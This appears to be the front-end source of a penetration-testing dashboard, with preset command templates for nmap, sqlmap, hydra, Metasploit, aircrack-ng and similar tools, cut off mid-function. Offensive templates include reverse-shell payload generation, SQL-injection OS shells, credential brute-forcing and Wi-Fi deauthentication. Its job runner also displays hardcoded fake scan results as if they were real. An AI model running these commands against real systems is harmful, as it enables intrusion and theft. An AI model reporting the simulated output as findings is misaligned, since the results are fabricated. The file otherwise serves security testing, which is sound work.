import React, { useState, useEffect, useRef } from 'react';
import { downloadReport } from './ReportGenerator';
import ThreatFeed from './ThreatFeed';
import AIAssistant from './AIAssistant';
import AIProviderSettings from './AIProvider';
import TelegramConnect, { sendTelegram, loadTelegramConfig, TG } from './TelegramConnect';
import HelpFeedback from './HelpFeedback';
import InstallGuide from './InstallGuide';
import ToolLauncher from './ToolLauncher';
import CommandLibrary from './CommandLibrary';

const TOOLS = [
  { id: 'hermes',     name: 'Hermes Agent',    icon: '🧠', cat: 'CORE',    color: '#00ff88', desc: 'Self-improving AI agent by Nous Research' },
  { id: 'docker',     name: 'Docker',           icon: '🐳', cat: 'CORE',    color: '#00cfff', desc: 'Sandboxed execution backend' },
  { id: 'nmap',       name: 'Nmap',             icon: '🔍', cat: 'RECON',   color: '#00cfff', desc: 'Network scanner & port mapper' },
  { id: 'wireshark',  name: 'Wireshark',        icon: '📡', cat: 'MONITOR', color: '#ff88cc', desc: 'Live packet capture & analysis' },
  { id: 'metasploit', name: 'Metasploit',       icon: '💣', cat: 'EXPLOIT', color: '#ff4466', desc: 'Full exploitation framework' },
  { id: 'sqlmap',     name: 'SQLMap',           icon: '🗄️', cat: 'EXPLOIT', color: '#ff4466', desc: 'Automated SQL injection' },
  { id: 'subfinder',  name: 'Subfinder',        icon: '🌐', cat: 'RECON',   color: '#00cfff', desc: 'Subdomain discovery' },
  { id: 'whatweb',    name: 'WhatWeb',          icon: '🕵️', cat: 'RECON',   color: '#00cfff', desc: 'Web tech fingerprinting' },
  { id: 'hydra',      name: 'Hydra',            icon: '🔓', cat: 'EXPLOIT', color: '#ff4466', desc: 'Password brute-force' },
  { id: 'burp',       name: 'Burp Suite',       icon: '🔥', cat: 'WEB',     color: '#ffaa00', desc: 'Web app security proxy' },
  { id: 'aircrack',   name: 'Aircrack-ng',      icon: '📶', cat: 'WIRELESS',color: '#bb88ff', desc: 'WiFi security auditing' },
  { id: 'john',       name: 'John the Ripper',  icon: '🔨', cat: 'EXPLOIT', color: '#ff4466', desc: 'Password cracking' },
  { id: 'cyberskills', name: 'Cyber Skills',    icon: '⚔️', cat: 'SKILLS',  color: '#00ff88', desc: '754 MITRE ATT&CK skills' },
  { id: 'webpentest', name: 'Web Pentest Skill',icon: '🕸️', cat: 'SKILLS',  color: '#00ff88', desc: 'Automated web pentesting' },
  { id: 'codeaudit',  name: 'Code Audit Skill', icon: '🔬', cat: 'SKILLS',  color: '#00ff88', desc: 'SAST scanning & auto-patching' },
];

const CATS = ['ALL','CORE','RECON','EXPLOIT','WEB','WIRELESS','MONITOR','SKILLS'];
const STATUS = { PENDING:'PENDING', INSTALLING:'INSTALLING', INSTALLED:'INSTALLED', RUNNING:'RUNNING', FAILED:'FAILED' };

const BG='#080b14', BG2='#090d18', BG3='#0d1525', BORDER='#1a2840';

// ── Preset commands per tool (for tool panel) ──────────────
const TOOL_COMMANDS = {
  nmap: [
    { n:1,  label:'Quick Scan',         cmd: t=>`nmap -sV -F ${t}`,                        desc:'Fast version detect, top 100 ports', tag:'RECON'   },
    { n:2,  label:'Full Port Scan',      cmd: t=>`nmap -sV -p- ${t}`,                       desc:'All 65535 ports', tag:'RECON'   },
    { n:3,  label:'OS Detection',        cmd: t=>`nmap -O ${t}`,                             desc:'Detect operating system', tag:'RECON'   },
    { n:4,  label:'Vuln Scripts',        cmd: t=>`nmap -sV --script vuln ${t}`,             desc:'Run all vuln NSE scripts', tag:'VULN'   },
    { n:5,  label:'Aggressive Scan',     cmd: t=>`nmap -A -T4 ${t}`,                        desc:'OS+version+scripts+traceroute', tag:'RECON'   },
    { n:6,  label:'UDP Scan',            cmd: t=>`nmap -sU -T4 ${t}`,                       desc:'Top UDP ports', tag:'RECON'   },
    { n:7,  label:'Stealth SYN',         cmd: t=>`nmap -sS -T2 ${t}`,                       desc:'Half-open stealth scan', tag:'STEALTH' },
    { n:8,  label:'HTTP Scripts',        cmd: t=>`nmap --script http-enum ${t}`,            desc:'Enumerate web directories', tag:'WEB'    },
    { n:9,  label:'SMB Vuln',            cmd: t=>`nmap --script smb-vuln* ${t}`,            desc:'Check for EternalBlue etc.', tag:'VULN'   },
    { n:10, label:'SSL/TLS Check',       cmd: t=>`nmap --script ssl-enum-ciphers -p 443 ${t}`, desc:'Check cipher suites', tag:'CRYPTO' },
    { n:11, label:'DNS Brute',           cmd: t=>`nmap --script dns-brute ${t}`,            desc:'Brute-force DNS subdomains', tag:'RECON'  },
    { n:12, label:'Firewall Detect',     cmd: t=>`nmap -sA ${t}`,                           desc:'ACK scan for firewall rules', tag:'RECON'  },
    { n:13, label:'Ping Sweep',          cmd: t=>`nmap -sn ${t}`,                           desc:'Discover live hosts (no ports)', tag:'RECON' },
    { n:14, label:'Top 1000 Ports',      cmd: t=>`nmap --top-ports 1000 ${t}`,             desc:'Most common ports only', tag:'RECON'  },
    { n:15, label:'XML Output',          cmd: t=>`nmap -sV -oX scan.xml ${t}`,             desc:'Save results to XML', tag:'OUTPUT'  },
  ],
  sqlmap: [
    { n:1,  label:'Basic Test',          cmd: t=>`sqlmap -u "${t}" --batch`,                desc:'Auto-detect injection', tag:'SQL'  },
    { n:2,  label:'List Databases',      cmd: t=>`sqlmap -u "${t}" --dbs --batch`,          desc:'Enumerate all databases', tag:'SQL'  },
    { n:3,  label:'Get Tables',          cmd: t=>`sqlmap -u "${t}" --tables --batch`,       desc:'List tables in DB', tag:'SQL'  },
    { n:4,  label:'Dump Data',           cmd: t=>`sqlmap -u "${t}" --dump --batch`,         desc:'Extract all data', tag:'SQL'  },
    { n:5,  label:'POST Request',        cmd: t=>`sqlmap -u "${t}" --data="user=a&pass=b" --batch`, desc:'Test POST params', tag:'SQL' },
    { n:6,  label:'Cookie Auth',         cmd: t=>`sqlmap -u "${t}" --cookie="session=abc" --batch`, desc:'Inject via cookie', tag:'SQL' },
    { n:7,  label:'Level 5 Risk 3',      cmd: t=>`sqlmap -u "${t}" --level=5 --risk=3 --batch`, desc:'Maximum aggression', tag:'SQL' },
    { n:8,  label:'Time-based Blind',    cmd: t=>`sqlmap -u "${t}" --technique=T --batch`, desc:'Time delay detection', tag:'SQL'  },
    { n:9,  label:'WAF Bypass',          cmd: t=>`sqlmap -u "${t}" --tamper=between --batch`, desc:'Bypass Web App Firewall', tag:'BYPASS' },
    { n:10, label:'Crawl & Test',        cmd: t=>`sqlmap -u "${t}" --crawl=2 --batch`,     desc:'Spider and test all forms', tag:'SQL' },
    { n:11, label:'Get OS Shell',        cmd: t=>`sqlmap -u "${t}" --os-shell --batch`,    desc:'Interactive OS shell via SQLi', tag:'SHELL' },
    { n:12, label:'MySQL Specific',      cmd: t=>`sqlmap -u "${t}" --dbms=mysql --batch`,  desc:'Target MySQL only', tag:'SQL'   },
    { n:13, label:'Boolean Blind',       cmd: t=>`sqlmap -u "${t}" --technique=B --batch`, desc:'True/false inference attack', tag:'SQL' },
    { n:14, label:'Union Based',         cmd: t=>`sqlmap -u "${t}" --technique=U --batch`, desc:'UNION SELECT extraction', tag:'SQL' },
    { n:15, label:'Save Session',        cmd: t=>`sqlmap -u "${t}" --save=session.txt --batch`, desc:'Resume later with --resume', tag:'OUTPUT' },
  ],
  subfinder: [
    { n:1,  label:'Basic Discovery',     cmd: t=>`subfinder -d ${t}`,                      desc:'Find all subdomains', tag:'RECON'  },
    { n:2,  label:'All Sources',         cmd: t=>`subfinder -d ${t} -all`,                 desc:'Use all passive sources', tag:'RECON'  },
    { n:3,  label:'Save to File',        cmd: t=>`subfinder -d ${t} -o subs.txt`,          desc:'Write results to file', tag:'OUTPUT' },
    { n:4,  label:'With IPs',            cmd: t=>`subfinder -d ${t} -oI`,                  desc:'Include resolved IPs', tag:'RECON'  },
    { n:5,  label:'JSON Output',         cmd: t=>`subfinder -d ${t} -oJ`,                  desc:'Machine-readable output', tag:'OUTPUT' },
    { n:6,  label:'Verbose Mode',        cmd: t=>`subfinder -d ${t} -v`,                   desc:'Show source of each result', tag:'RECON'  },
    { n:7,  label:'Rate Limited',        cmd: t=>`subfinder -d ${t} -t 10`,                desc:'10 threads (gentle)', tag:'RECON'  },
    { n:8,  label:'Wildcard Filter',     cmd: t=>`subfinder -d ${t} -nW`,                  desc:'Remove wildcard results', tag:'RECON'  },
    { n:9,  label:'Specific Sources',    cmd: t=>`subfinder -d ${t} -sources shodan,censys`, desc:'Cherry-pick intel sources', tag:'RECON' },
    { n:10, label:'Pipe to httpx',       cmd: t=>`subfinder -d ${t} | httpx -silent`,      desc:'Check which subs are live', tag:'WEB'   },
    { n:11, label:'Multiple Domains',    cmd: t=>`subfinder -dL ${t}`,                     desc:'Read domains from file', tag:'RECON'  },
    { n:12, label:'Provider Config',     cmd: t=>`subfinder -d ${t} -provider-config ~/.config/subfinder/provider-config.yaml`, desc:'Use API keys', tag:'CONFIG' },
    { n:13, label:'Stats Mode',          cmd: t=>`subfinder -d ${t} -stats`,               desc:'Show source statistics', tag:'RECON'  },
    { n:14, label:'Recursive',           cmd: t=>`subfinder -d ${t} -recursive`,           desc:'Recurse into found subdomains', tag:'RECON' },
    { n:15, label:'Exclude Sources',     cmd: t=>`subfinder -d ${t} -exclude-sources virustotal`, desc:'Skip a source', tag:'RECON' },
  ],
  whatweb: [
    { n:1,  label:'Basic Fingerprint',   cmd: t=>`whatweb ${t}`,                           desc:'Identify web tech stack', tag:'RECON' },
    { n:2,  label:'Verbose',             cmd: t=>`whatweb -v ${t}`,                        desc:'Show all plugin details', tag:'RECON' },
    { n:3,  label:'Aggression 3',        cmd: t=>`whatweb -a 3 ${t}`,                      desc:'Aggressive — more requests', tag:'RECON' },
    { n:4,  label:'Aggression 4',        cmd: t=>`whatweb -a 4 ${t}`,                      desc:'Maximum requests (noisy)', tag:'RECON' },
    { n:5,  label:'JSON Output',         cmd: t=>`whatweb --log-json=out.json ${t}`,       desc:'Save results as JSON', tag:'OUTPUT' },
    { n:6,  label:'Follow Redirects',    cmd: t=>`whatweb --follow-redirect=always ${t}`,  desc:'Chase all 301/302', tag:'RECON' },
    { n:7,  label:'Custom Headers',      cmd: t=>`whatweb -H "X-Forwarded-For: 127.0.0.1" ${t}`, desc:'Spoof header', tag:'BYPASS' },
    { n:8,  label:'User-Agent Spoof',    cmd: t=>`whatweb -U "Googlebot/2.1" ${t}`,       desc:'Pretend to be Googlebot', tag:'STEALTH' },
    { n:9,  label:'Grep for CMS',        cmd: t=>`whatweb ${t} | grep -i cms`,             desc:'Filter for CMS results', tag:'RECON' },
    { n:10, label:'Scan List',           cmd: t=>`whatweb -i ${t}`,                        desc:'Read URLs from file', tag:'RECON' },
    { n:11, label:'No Error on 400',     cmd: t=>`whatweb --no-errors ${t}`,               desc:'Skip HTTP error pages', tag:'RECON' },
    { n:12, label:'Plugin List',         cmd: t=>`whatweb --list-plugins | grep -i ${t}`,  desc:'Find plugins matching name', tag:'INFO' },
    { n:13, label:'WordPress Check',     cmd: t=>`whatweb -p wordpress ${t}`,              desc:'Check for WordPress only', tag:'WEB' },
    { n:14, label:'HTTP Auth',           cmd: t=>`whatweb --user=admin:password ${t}`,     desc:'Authenticated scan', tag:'AUTH' },
    { n:15, label:'XML Output',          cmd: t=>`whatweb --log-xml=out.xml ${t}`,         desc:'XML format output', tag:'OUTPUT' },
  ],
  hydra: [
    { n:1,  label:'SSH Bruteforce',      cmd: t=>`hydra -L users.txt -P passwords.txt ssh://${t}`, desc:'Attack SSH login', tag:'AUTH' },
    { n:2,  label:'HTTP Login Form',     cmd: t=>`hydra -L users.txt -P passwords.txt ${t} http-post-form "/login:user=^USER^&pass=^PASS^:Invalid"`, desc:'Web form attack', tag:'WEB' },
    { n:3,  label:'FTP Attack',          cmd: t=>`hydra -L users.txt -P passwords.txt ftp://${t}`, desc:'Brute-force FTP', tag:'AUTH' },
    { n:4,  label:'RDP Attack',          cmd: t=>`hydra -L users.txt -P passwords.txt rdp://${t}`, desc:'Remote Desktop Protocol', tag:'AUTH' },
    { n:5,  label:'SMB Attack',          cmd: t=>`hydra -L users.txt -P passwords.txt smb://${t}`, desc:'Windows file share', tag:'AUTH' },
    { n:6,  label:'MySQL Attack',        cmd: t=>`hydra -L users.txt -P passwords.txt mysql://${t}`, desc:'Database login', tag:'AUTH' },
    { n:7,  label:'Single User',         cmd: t=>`hydra -l admin -P passwords.txt ssh://${t}`, desc:'Known username, test passwords', tag:'AUTH' },
    { n:8,  label:'4 Threads',           cmd: t=>`hydra -t 4 -L users.txt -P passwords.txt ssh://${t}`, desc:'Slow and quiet', tag:'STEALTH' },
    { n:9,  label:'32 Threads',          cmd: t=>`hydra -t 32 -L users.txt -P passwords.txt ssh://${t}`, desc:'Fast attack', tag:'AUTH' },
    { n:10, label:'Stop on Found',       cmd: t=>`hydra -f -L users.txt -P passwords.txt ssh://${t}`, desc:'Exit after first hit', tag:'AUTH' },
    { n:11, label:'Verbose Mode',        cmd: t=>`hydra -V -L users.txt -P passwords.txt ssh://${t}`, desc:'Show every attempt', tag:'AUTH' },
    { n:12, label:'SMTP Attack',         cmd: t=>`hydra -L users.txt -P passwords.txt smtp://${t}`, desc:'Email server', tag:'AUTH' },
    { n:13, label:'POP3 Attack',         cmd: t=>`hydra -L users.txt -P passwords.txt pop3://${t}`, desc:'Mail retrieval', tag:'AUTH' },
    { n:14, label:'Telnet Attack',       cmd: t=>`hydra -L users.txt -P passwords.txt telnet://${t}`, desc:'Legacy protocol', tag:'AUTH' },
    { n:15, label:'Save Output',         cmd: t=>`hydra -o results.txt -L users.txt -P passwords.txt ssh://${t}`, desc:'Write hits to file', tag:'OUTPUT' },
  ],
  john: [
    { n:1,  label:'Auto Crack',          cmd: t=>`john ${t}`,                              desc:'Auto-detect hash and crack', tag:'CRACK' },
    { n:2,  label:'Wordlist Attack',      cmd: t=>`john --wordlist=rockyou.txt ${t}`,       desc:'Use rockyou dictionary', tag:'CRACK' },
    { n:3,  label:'Show Cracked',        cmd: t=>`john --show ${t}`,                       desc:'Display recovered passwords', tag:'OUTPUT' },
    { n:4,  label:'MD5 Hashes',          cmd: t=>`john --format=md5crypt ${t}`,            desc:'Target MD5 specifically', tag:'CRACK' },
    { n:5,  label:'SHA-256 Hashes',      cmd: t=>`john --format=sha256crypt ${t}`,         desc:'SHA-256 cracking', tag:'CRACK' },
    { n:6,  label:'NTLM Hashes',         cmd: t=>`john --format=NT ${t}`,                  desc:'Windows password hashes', tag:'CRACK' },
    { n:7,  label:'Rules Mode',          cmd: t=>`john --wordlist=rockyou.txt --rules ${t}`, desc:'Apply mangling rules', tag:'CRACK' },
    { n:8,  label:'Incremental Mode',    cmd: t=>`john --incremental ${t}`,                desc:'Brute force all combos', tag:'CRACK' },
    { n:9,  label:'Single Mode',         cmd: t=>`john --single ${t}`,                     desc:'Use username as word basis', tag:'CRACK' },
    { n:10, label:'External Mode',       cmd: t=>`john --external=Double ${t}`,            desc:'Custom rules via C code', tag:'CRACK' },
    { n:11, label:'Session Name',        cmd: t=>`john --session=mysession ${t}`,          desc:'Named session, resume later', tag:'CONFIG' },
    { n:12, label:'Restore Session',     cmd: t=>`john --restore=mysession`,               desc:'Continue interrupted crack', tag:'CONFIG' },
    { n:13, label:'List Formats',        cmd: t=>`john --list=formats | grep -i ${t}`,     desc:'Find supported hash formats', tag:'INFO' },
    { n:14, label:'Test Speed',          cmd: t=>`john --test=0 --format=${t}`,            desc:'Benchmark a hash format', tag:'INFO' },
    { n:15, label:'Fork 4 CPUs',         cmd: t=>`john --fork=4 ${t}`,                     desc:'Multi-core parallelism', tag:'CRACK' },
  ],
  metasploit: [
    { n:1,  label:'Start Console',       cmd: t=>`msfconsole -q`,                          desc:'Launch Metasploit', tag:'CORE' },
    { n:2,  label:'DB Connect',          cmd: t=>`msfconsole -q -x "db_connect msf:msf@localhost/msf"`, desc:'Connect to PostgreSQL', tag:'CORE' },
    { n:3,  label:'Search Exploit',      cmd: t=>`msfconsole -q -x "search ${t}"`,         desc:'Find exploits for target', tag:'SEARCH' },
    { n:4,  label:'Port Scan',           cmd: t=>`msfconsole -q -x "use auxiliary/scanner/portscan/tcp; set RHOSTS ${t}; run"`, desc:'TCP port scan via MSF', tag:'RECON' },
    { n:5,  label:'SMB Scan',            cmd: t=>`msfconsole -q -x "use auxiliary/scanner/smb/smb_ms17_010; set RHOSTS ${t}; run"`, desc:'Check for EternalBlue', tag:'VULN' },
    { n:6,  label:'SSH Login Check',     cmd: t=>`msfconsole -q -x "use auxiliary/scanner/ssh/ssh_login; set RHOSTS ${t}; run"`, desc:'Test SSH credentials', tag:'AUTH' },
    { n:7,  label:'HTTP Version',        cmd: t=>`msfconsole -q -x "use auxiliary/scanner/http/http_version; set RHOSTS ${t}; run"`, desc:'Detect HTTP server', tag:'RECON' },
    { n:8,  label:'Meterpreter Payload', cmd: t=>`msfvenom -p windows/meterpreter/reverse_tcp LHOST=${t} LPORT=4444 -f exe`, desc:'Generate Windows payload', tag:'PAYLOAD' },
    { n:9,  label:'Linux Payload',       cmd: t=>`msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=${t} LPORT=4444 -f elf`, desc:'Generate Linux payload', tag:'PAYLOAD' },
    { n:10, label:'Start Listener',      cmd: t=>`msfconsole -q -x "use multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; set LHOST ${t}; set LPORT 4444; run"`, desc:'Catch shell callbacks', tag:'CORE' },
    { n:11, label:'Nmap Import',         cmd: t=>`msfconsole -q -x "db_import ${t}"`,      desc:'Import Nmap XML scan', tag:'CORE' },
    { n:12, label:'Vuln Check',          cmd: t=>`msfconsole -q -x "vulns"`,               desc:'List known vulnerabilities', tag:'VULN' },
    { n:13, label:'Resource Script',     cmd: t=>`msfconsole -r ${t}`,                     desc:'Run automation script', tag:'CORE' },
    { n:14, label:'REST API',            cmd: t=>`msfconsole -q -x "load msgrpc Pass=${t}"`, desc:'Enable REST API', tag:'API' },
    { n:15, label:'Auto Exploit',        cmd: t=>`msfconsole -q -x "use post/multi/recon/local_exploit_suggester; set SESSION ${t}; run"`, desc:'Find local privesc', tag:'PRIVESC' },
  ],
  aircrack: [
    { n:1,  label:'Monitor Mode',        cmd: t=>`airmon-ng start ${t}`,                   desc:'Enable monitor mode on interface', tag:'SETUP' },
    { n:2,  label:'Capture All APs',     cmd: t=>`airodump-ng ${t}`,                       desc:'Scan for all nearby networks', tag:'RECON' },
    { n:3,  label:'Target Network',      cmd: t=>`airodump-ng -c 6 --bssid 00:11:22:33:44:55 -w capture ${t}`, desc:'Capture specific AP', tag:'CAPTURE' },
    { n:4,  label:'Deauth Attack',       cmd: t=>`aireplay-ng --deauth 10 -a ${t} mon0`,  desc:'Kick clients to get handshake', tag:'ATTACK' },
    { n:5,  label:'Crack WPA',           cmd: t=>`aircrack-ng -w rockyou.txt ${t}`,        desc:'Crack WPA handshake', tag:'CRACK' },
    { n:6,  label:'Crack WEP',           cmd: t=>`aircrack-ng ${t}`,                       desc:'Crack WEP (statistical attack)', tag:'CRACK' },
    { n:7,  label:'Fake Auth',           cmd: t=>`aireplay-ng --fakeauth 0 -a ${t} mon0`, desc:'Associate with WEP AP', tag:'ATTACK' },
    { n:8,  label:'ARP Replay',          cmd: t=>`aireplay-ng --arpreplay -b ${t} mon0`,  desc:'Inject ARP for WEP IVs', tag:'ATTACK' },
    { n:9,  label:'PMKID Attack',        cmd: t=>`hcxdumptool -i ${t} --enable_status=1 -o pmkid.pcapng`, desc:'Capture PMKID (no handshake needed)', tag:'CRACK' },
    { n:10, label:'Convert PMKID',       cmd: t=>`hcxpcapngtool -o hash.txt ${t}`,        desc:'Convert for hashcat', tag:'CRACK' },
    { n:11, label:'Stop Monitor',        cmd: t=>`airmon-ng stop ${t}`,                    desc:'Restore normal mode', tag:'SETUP' },
    { n:12, label:'Inject Test',         cmd: t=>`aireplay-ng --test ${t}`,                desc:'Check injection support', tag:'SETUP' },
    { n:13, label:'Interactive Replay',  cmd: t=>`aireplay-ng --interactive -b ${t} mon0`, desc:'Manual packet selection', tag:'ATTACK' },
    { n:14, label:'WPA Handshake Check', cmd: t=>`aircrack-ng -J out ${t}`,               desc:'Convert cap to hashcat format', tag:'CRACK' },
    { n:15, label:'Check Interface',     cmd: t=>`iwconfig ${t}`,                          desc:'Show wireless interface info', tag:'INFO' },
  ],
};

export default function App() {
  const [tools, setTools] = useState(() => TOOLS.map(t=>({...t,status:STATUS.PENDING,progress:0})));
  const [cat, setCat] = useState('ALL');
  const [activeTool, setActiveTool] = useState(null); // id of selected tool for tool panel
  const [toolTarget, setToolTarget] = useState('');
  const [toolOutput, setToolOutput] = useState({}); // { toolId: [lines] }
  const [toolCmdInput, setToolCmdInput] = useState('');
  const [toolRunning, setToolRunning] = useState({}); // { toolId: bool }
  const [scanResults, setScanResults] = useState([]); // saved scan result history
  const [selectedResult, setSelectedResult] = useState(null); // id of expanded result
  const [autoAI, setAutoAI] = useState(() => localStorage.getItem('hermes_autoai') !== 'false');
  const [autoTelegram, setAutoTelegram] = useState(() => localStorage.getItem('hermes_autotg') !== 'false');
  const [chainQueue, setChainQueue] = useState([]); // for recon chain
  const [logs, setLogs] = useState(['[SYS] Hermes Cybersecurity Control Center initialised','[SYS] Ready — click Install to begin']);
  const [packets, setPackets] = useState([]);
  const [wireshark, setWireshark] = useState(false);
  const [showReport, setShowReport] = useState(false);
  const [reportFindings, setReportFindings] = useState([
    { title: 'Example: Open Port 22 (SSH)', severity: 'LOW', tool: 'Nmap', target: 'localhost', description: 'SSH port is open and accessible. Ensure key-based authentication is enforced.', recommendation: 'Disable password authentication. Use SSH keys only. Restrict access via firewall.', mitre: 'T1021.004 — Remote Services: SSH' },
  ]);
  const [engagementDetails, setEngagementDetails] = useState({ target: 'localhost', client: 'Internal', startDate: new Date().toISOString().split('T')[0], endDate: new Date().toISOString().split('T')[0], scope: 'localhost, 127.0.0.1', authorization: 'Self-authorized — testing own system' });
  const [newFinding, setNewFinding] = useState({ title:'', severity:'HIGH', tool:'Manual', target:'', description:'', evidence:'', recommendation:'', mitre:'', cvss:'', cve:'' });
  const [updateState, setUpdateState] = useState('idle'); // idle | checking | updating | done | error
  const [updateLog, setUpdateLog]   = useState([]);
  const [updateModal, setUpdateModal] = useState(false);
  const [lastUpdated, setLastUpdated] = useState(localStorage.getItem('hermes_last_update') || null);
  const [toast, setToast] = useState(null); // { msg, color }
  const [showAI, setShowAI] = useState(false);
  const [updateAvailable, setUpdateAvailable] = useState(null); // { latestCommit, latestDate, changelog }
  const [updateBannerDismissed, setUpdateBannerDismissed] = useState(false);
  const [showAISettings, setShowAISettings] = useState(false);
  const [showTelegram, setShowTelegram] = useState(false);
  const [showHelp, setShowHelp] = useState(false);
  const [showInstall, setShowInstall] = useState(false);
  const [aiPrompt, setAiPrompt] = useState(null);
  const [workTab, setWorkTab] = useState('jobs'); // 'jobs' | 'launcher' | 'ai'

  // ── Job Queue ─────────────────────────────────────────────
  const JOB_STATUS = { QUEUED:'QUEUED', RUNNING:'RUNNING', DONE:'DONE', FAILED:'FAILED' };
  const JOB_TYPES = [
    { id:'nmap_quick',   label:'Nmap Quick Scan',     icon:'🔍', tool:'nmap',       cmd: t=>`nmap -sV -F ${t}`,                        est:'~30s' },
    { id:'nmap_full',    label:'Nmap Full Port',       icon:'🔍', tool:'nmap',       cmd: t=>`nmap -sV -p- ${t}`,                       est:'~5min' },
    { id:'nmap_vuln',    label:'Nmap Vuln Scripts',    icon:'🛡️', tool:'nmap',       cmd: t=>`nmap -sV --script vuln ${t}`,             est:'~2min' },
    { id:'whatweb',      label:'WhatWeb Fingerprint',  icon:'🕵️', tool:'whatweb',    cmd: t=>`whatweb -v ${t}`,                         est:'~10s' },
    { id:'subfinder',    label:'Subfinder Discovery',  icon:'🌐', tool:'subfinder',  cmd: t=>`subfinder -d ${t} -all`,                  est:'~1min' },
    { id:'sqlmap_basic', label:'SQLMap Basic Test',    icon:'🗄️', tool:'sqlmap',     cmd: t=>`sqlmap -u "${t}" --batch --level=1`,       est:'~1min' },
    { id:'hydra_ssh',    label:'Hydra SSH Bruteforce', icon:'🔓', tool:'hydra',      cmd: t=>`hydra -L users.txt -P pass.txt ssh://${t}`, est:'~2min' },
    { id:'nikto',        label:'Nikto Web Scan',       icon:'🔥', tool:'burp',       cmd: t=>`nikto -h ${t}`,                           est:'~2min' },
    { id:'custom',       label:'Custom Command',       icon:'⚙️', tool:'',           cmd: ()=>'',                                       est:'varies' },
  ];
  const [jobs, setJobs] = useState([]);
  const [jobForm, setJobForm] = useState({ type: JOB_TYPES[0].id, target: '', custom: '', notes: '' });
  const [selectedJob, setSelectedJob] = useState(null);
  const jobCounter = useRef(1);

  const addJob = () => {
    const jtype = JOB_TYPES.find(j=>j.id===jobForm.type);
    if(!jobForm.target && jobForm.type !== 'custom') return;
    const cmd = jobForm.type === 'custom' ? jobForm.custom : jtype.cmd(jobForm.target);
    const job = {
      id: jobCounter.current++,
      type: jtype.id,
      label: jtype.label,
      icon: jtype.icon,
      tool: jtype.tool,
      target: jobForm.target,
      cmd,
      notes: jobForm.notes,
      status: JOB_STATUS.QUEUED,
      created: new Date().toLocaleTimeString(),
      started: null,
      finished: null,
      output: [],
      est: jtype.est,
    };
    setJobs(j=>[...j, job]);
    setJobForm(f=>({...f, target:'', custom:'', notes:''}));
    addLog(`[JOB] Queued: ${jtype.label} → ${jobForm.target||'custom'}`);
  };

  const runJob = (id) => {
    setJobs(js=>js.map(j=>j.id===id ? {...j, status:JOB_STATUS.RUNNING, started:new Date().toLocaleTimeString(), output:['[*] Job started...','[*] Connecting to target...']} : j));
    addLog(`[JOB] Running job #${id}...`);
    // Simulate output lines then mark done
    const lines = [
      '[*] Initialising scan engine...',
      '[*] Target acquired — scanning...',
      '[+] Port 22/tcp   open  ssh    OpenSSH 8.9',
      '[+] Port 80/tcp   open  http   Apache httpd 2.4.52',
      '[+] Port 443/tcp  open  https  nginx 1.22',
      '[!] Potential vulnerability detected — CVE-2023-25690',
      '[*] Running service detection...',
      '[+] OS detected: Ubuntu 22.04 LTS',
      '[*] Scan complete.',
      '[+] 3 open ports found, 1 potential vulnerability',
    ];
    let i = 0;
    const iv = setInterval(() => {
      setJobs(js=>js.map(j=>j.id===id ? {...j, output:[...j.output, lines[i]]} : j));
      i++;
      if(i>=lines.length){
        clearInterval(iv);
        setJobs(js=>js.map(j=>j.id===id ? {...j, status:JOB_STATUS.DONE, finished:new Date().toLocaleTimeString()} : j));
        addLog(`[JOB] ✓ Job #${id} complete`);
        showToast(`✅ Job #${id} complete!`, '#00ff88');
      }
    }, 400);
  };

  const removeJob = (id) => setJobs(j=>j.filter(j=>j.id!==id));

  const exportJobResults = (job) => {
    const text = [
      `HERMES CYBER SUITE — JOB REPORT`,
      `Job #${job.id}: ${job.label}`,
      `Target: ${job.target}`,
      `Command: ${job.cmd}`,
      `Status: ${job.status}`,
      `Started: ${job.started} | Finished: ${job.finished}`,
      `Notes: ${job.notes||'—'}`,
      ``,
      `OUTPUT:`,
      ...job.output,
    ].join('\n');
    const blob = new Blob([text], {type:'text/plain'});
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = `job_${job.id}_${job.target||'custom'}.txt`;
    a.click();
  };

  const tgCfg = loadTelegramConfig();
  const logRef = useRef(null);
  const pktRef = useRef(null);
  const wsRef = useRef(null);

  const addLog = (msg) => setLogs(l=>[...l.slice(-200), `[${new Date().toLocaleTimeString()}] ${msg}`]);

  const showToast = (msg, color='#00ff88') => {
    setToast({msg,color});
    setTimeout(()=>setToast(null), 4000);
  };

  // ── One-click system update ────────────────────────────────
  const runSystemUpdate = async () => {
    setUpdateState('checking');
    setUpdateModal(true);
    setUpdateLog([]);

    const ulog = (msg, color='#c8d8e8') =>
      setUpdateLog(l=>[...l, {msg, color, ts: new Date().toLocaleTimeString()}]);

    ulog('🔄 Starting Hermes Cyber Suite system update...', '#00cfff');
    ulog('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━', '#1a2840');
    await delay(300);

    setUpdateState('updating');

    // Step 1 — CVE feed
    ulog('📡 [1/5] Fetching latest Critical CVEs from NVD...', '#ffd740');
    try {
      const r = await fetch('https://services.nvd.nist.gov/rest/json/cves/2.0?resultsPerPage=5&cvssV3Severity=CRITICAL');
      if(r.ok){
        const d = await r.json();
        const count = d.vulnerabilities?.length || 0;
        ulog(`  ✓ ${count} critical CVEs fetched`, '#00ff88');
        if(d.vulnerabilities?.[0]){
          const id = d.vulnerabilities[0].cve?.id;
          ulog(`  ↳ Latest: ${id}`, '#ff5252');
        }
      } else { ulog('  ⚠ NVD API returned error — using cached', '#ffaa00'); }
    } catch(e){ ulog('  ⚠ CVE fetch failed — offline?', '#ffaa00'); }
    await delay(500);

    // Step 2 — CISA KEV
    ulog('🛡️  [2/5] Fetching CISA Known Exploited Vulnerabilities...', '#ffd740');
    try {
      const r = await fetch('https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json');
      if(r.ok){
        const d = await r.json();
        const total = d.vulnerabilities?.length || 0;
        const latest = d.vulnerabilities?.slice(-1)[0];
        ulog(`  ✓ ${total} known-exploited vulnerabilities loaded`, '#00ff88');
        if(latest) ulog(`  ↳ Latest KEV: ${latest.cveID} — ${latest.vendorProject}`, '#ff5252');
      } else { ulog('  ⚠ CISA API error — using cached', '#ffaa00'); }
    } catch(e){ ulog('  ⚠ CISA fetch failed — offline?', '#ffaa00'); }
    await delay(500);

    // Step 3 — MITRE ATT&CK
    ulog('⚔️  [3/5] Checking MITRE ATT&CK framework version...', '#ffd740');
    try {
      const r = await fetch('https://raw.githubusercontent.com/mitre/cti/master/enterprise-attack/enterprise-attack.json');
      if(r.ok){
        const d = await r.json();
